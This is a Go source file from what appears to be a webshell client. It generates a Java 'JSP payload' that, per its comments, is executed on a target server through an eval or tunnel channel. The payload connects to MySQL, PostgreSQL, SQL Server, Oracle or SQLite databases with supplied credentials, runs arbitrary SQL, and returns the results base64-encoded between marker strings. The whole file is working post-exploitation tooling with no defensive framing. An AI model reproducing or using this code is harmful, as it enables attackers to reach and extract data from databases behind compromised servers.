package dbscript

// jspPayload 生成 JSP 运行时数据库 payload（Java 源码，由 EVAL/隧道编译执行）。
// payload 被放进类壳的 run() 方法体内，因此不能定义方法/内部类；所有逻辑内联。
func jspPayload(req Request) string {
	tpl := `String AS_A=new String(java.util.Base64.getDecoder().decode("{{ACTION}}"),java.nio.charset.StandardCharsets.UTF_8);
String AS_TYPE=new String(java.util.Base64.getDecoder().decode("{{TYPE}}"),java.nio.charset.StandardCharsets.UTF_8);
String AS_HOST=new String(java.util.Base64.getDecoder().decode("{{HOST}}"),java.nio.charset.StandardCharsets.UTF_8);
int AS_PORT={{PORT}};
String AS_DB=new String(java.util.Base64.getDecoder().decode("{{DATABASE}}"),java.nio.charset.StandardCharsets.UTF_8);
String AS_USER=new String(java.util.Base64.getDecoder().decode("{{USERNAME}}"),java.nio.charset.StandardCharsets.UTF_8);
String AS_PASS=new String(java.util.Base64.getDecoder().decode("{{PASSWORD}}"),java.nio.charset.StandardCharsets.UTF_8);
boolean AS_SID={{SID}};
String AS_SQL=new String(java.util.Base64.getDecoder().decode("{{SQL}}"),java.nio.charset.StandardCharsets.UTF_8);
int AS_MAX={{MAXROWS}};
String AS_OUT="";
java.sql.Connection AS_C=null;
String AS_DRIVER="";
try {
  if (AS_TYPE.equals("mysql")) {
    String AS_URL="jdbc:mysql://"+AS_HOST+":"+AS_PORT+"/"+AS_DB+"?useSSL=false&allowPublicKeyRetrieval=true&characterEncoding=UTF-8&connectTimeout=10000&socketTimeout=30000";
    String[] AS_D=new String[]{"com.mysql.cj.jdbc.Driver","com.mysql.jdbc.Driver","org.mariadb.jdbc.Driver"};
    String[] AS_U=new String[]{AS_URL,AS_URL,"jdbc:mariadb://"+AS_HOST+":"+AS_PORT+"/"+AS_DB+"?useSSL=false&connectTimeout=10000"};
    Throwable AS_LAST=null; boolean AS_LOADED=false;
    for (int AS_I=0; AS_I<AS_D.length && AS_C==null; AS_I++) {
      try { Class.forName(AS_D[AS_I]); AS_LOADED=true; AS_C=java.sql.DriverManager.getConnection(AS_U[AS_I],AS_USER,AS_PASS); AS_DRIVER="JDBC("+AS_D[AS_I]+")"; }
      catch (Throwable AS_T) { AS_LAST=AS_T; }
    }
    if (AS_C==null) { throw new Exception((AS_LOADED?"连接失败: ":"未找到 MySQL JDBC 驱动: ")+String.valueOf(AS_LAST)); }
  } else if (AS_TYPE.equals("postgresql")) {
    Class.forName("org.postgresql.Driver");
    String AS_URL="jdbc:postgresql://"+AS_HOST+":"+AS_PORT+"/"+(AS_DB.equals("")?"postgres":AS_DB)+"?connectTimeout=10&socketTimeout=30";
    AS_C=java.sql.DriverManager.getConnection(AS_URL,AS_USER,AS_PASS);
    AS_DRIVER="JDBC(org.postgresql.Driver)";
  } else if (AS_TYPE.equals("sqlserver")) {
    Class.forName("com.microsoft.sqlserver.jdbc.SQLServerDriver");
    String AS_URL="jdbc:sqlserver://"+AS_HOST+":"+AS_PORT+";encrypt=false;trustServerCertificate=true;loginTimeout=10";
    if (!AS_DB.equals("")) { AS_URL=AS_URL+";databaseName="+AS_DB; }
    AS_C=java.sql.DriverManager.getConnection(AS_URL,AS_USER,AS_PASS);
    AS_DRIVER="JDBC(mssql-jdbc)";
  } else if (AS_TYPE.equals("oracle")) {
    Class.forName("oracle.jdbc.OracleDriver");
    String AS_URL=AS_SID ? ("jdbc:oracle:thin:@"+AS_HOST+":"+AS_PORT+":"+AS_DB) : ("jdbc:oracle:thin:@//"+AS_HOST+":"+AS_PORT+"/"+AS_DB);
    AS_C=java.sql.DriverManager.getConnection(AS_URL,AS_USER,AS_PASS);
    AS_DRIVER="JDBC(oracle thin)";
  } else if (AS_TYPE.equals("sqlite")) {
    Class.forName("org.sqlite.JDBC");
    AS_C=java.sql.DriverManager.getConnection("jdbc:sqlite:"+AS_DB);
    AS_DRIVER="JDBC(sqlite-jdbc)";
  } else {
    throw new Exception("不支持的数据库类型: "+AS_TYPE);
  }
  java.sql.DriverManager.setLoginTimeout(10);
  if (AS_A.equals("test")) {
    String AS_VER="";
    try {
      java.sql.Statement AS_ST=AS_C.createStatement();
      try {
        java.sql.ResultSet AS_RS=AS_ST.executeQuery(AS_SQL);
        if (AS_RS.next()) { String AS_V=AS_RS.getString(1); if (AS_V!=null) AS_VER=AS_V; }
        AS_RS.close();
      } catch (Throwable AS_IGN) {}
      AS_ST.close();
    } catch (Throwable AS_IGN2) {}
    String AS_D2=AS_DRIVER.replace("\\","\\\\").replace("\"","\\\"").replace("\r","\\r").replace("\n","\\n").replace("\t","\\t");
    String AS_V2=AS_VER.replace("\\","\\\\").replace("\"","\\\"").replace("\r","\\r").replace("\n","\\n").replace("\t","\\t");
    AS_OUT="{\"success\":true,\"message\":\"连接成功\",\"driver\":\""+AS_D2+"\",\"version\":\""+AS_V2+"\"}";
  } else {
    java.sql.Statement AS_ST=AS_C.createStatement();
    if (AS_A.equals("exec")) {
      int AS_N=AS_ST.executeUpdate(AS_SQL);
      AS_OUT="{\"success\":true,\"isResultSet\":false,\"updateCount\":"+AS_N+"}";
    } else {
      if (AS_MAX>0) { AS_ST.setMaxRows(AS_MAX+1); }
      boolean AS_HAS=AS_ST.execute(AS_SQL);
      if (AS_HAS) {
        java.sql.ResultSet AS_RS=AS_ST.getResultSet();
        java.sql.ResultSetMetaData AS_MD=AS_RS.getMetaData();
        int AS_N=AS_MD.getColumnCount();
        StringBuilder AS_SB=new StringBuilder("{\"success\":true,\"isResultSet\":true,\"columns\":[");
        for (int AS_I=1; AS_I<=AS_N; AS_I++) {
          if (AS_I>1) { AS_SB.append(','); }
          String AS_CN=AS_MD.getColumnLabel(AS_I);
          AS_CN=AS_CN.replace("\\","\\\\").replace("\"","\\\"").replace("\r","\\r").replace("\n","\\n").replace("\t","\\t");
          AS_SB.append('"').append(AS_CN).append('"');
        }
        AS_SB.append("],\"rows\":[");
        int AS_CNT=0; boolean AS_TR=false;
        while (AS_RS.next()) {
          if (AS_MAX>0 && AS_CNT>=AS_MAX) { AS_TR=true; break; }
          if (AS_CNT>0) { AS_SB.append(','); }
          AS_SB.append('[');
          for (int AS_I=1; AS_I<=AS_N; AS_I++) {
            if (AS_I>1) { AS_SB.append(','); }
            String AS_V=AS_RS.getString(AS_I);
            if (AS_V==null || AS_RS.wasNull()) { AS_SB.append("null"); }
            else {
              if (AS_V.length()>2000) { AS_V=AS_V.substring(0,2000)+"..."; }
              AS_V=AS_V.replace("\\","\\\\").replace("\"","\\\"").replace("\r","\\r").replace("\n","\\n").replace("\t","\\t");
              AS_SB.append('"').append(AS_V).append('"');
            }
          }
          AS_SB.append(']');
          AS_CNT++;
        }
        AS_SB.append("],\"rowCount\":").append(AS_CNT);
        if (AS_TR) { AS_SB.append(",\"truncated\":true"); }
        AS_SB.append('}');
        AS_OUT=AS_SB.toString();
        AS_RS.close();
      } else {
        int AS_N=AS_ST.getUpdateCount();
        AS_OUT="{\"success\":true,\"isResultSet\":false,\"updateCount\":"+AS_N+"}";
      }
    }
    AS_ST.close();
  }
} catch (Throwable AS_E) {
  String AS_M=String.valueOf(AS_E);
  AS_M=AS_M.replace("\\","\\\\").replace("\"","\\\"").replace("\r","\\r").replace("\n","\\n").replace("\t","\\t");
  AS_OUT="{\"success\":false,\"message\":\""+AS_M+"\"}";
} finally {
  if (AS_C!=null) { try { AS_C.close(); } catch (Throwable AS_IGN3) {} }
}
out.print("ASPARTAME_DB_BEGIN"+java.util.Base64.getEncoder().encodeToString(AS_OUT.getBytes(java.nio.charset.StandardCharsets.UTF_8))+"ASPARTAME_DB_END");`

	return fill(tpl,
		"{{ACTION}}", b64(req.Action),
		"{{TYPE}}", b64(req.Type),
		"{{HOST}}", b64(req.Host),
		"{{PORT}}", itoa(req.Port),
		"{{DATABASE}}", b64(req.Database),
		"{{USERNAME}}", b64(req.Username),
		"{{PASSWORD}}", b64(req.Password),
		"{{SID}}", boolWord(req.Sid),
		"{{SQL}}", b64(req.SQL),
		"{{MAXROWS}}", itoa(req.MaxRows),
	)
}
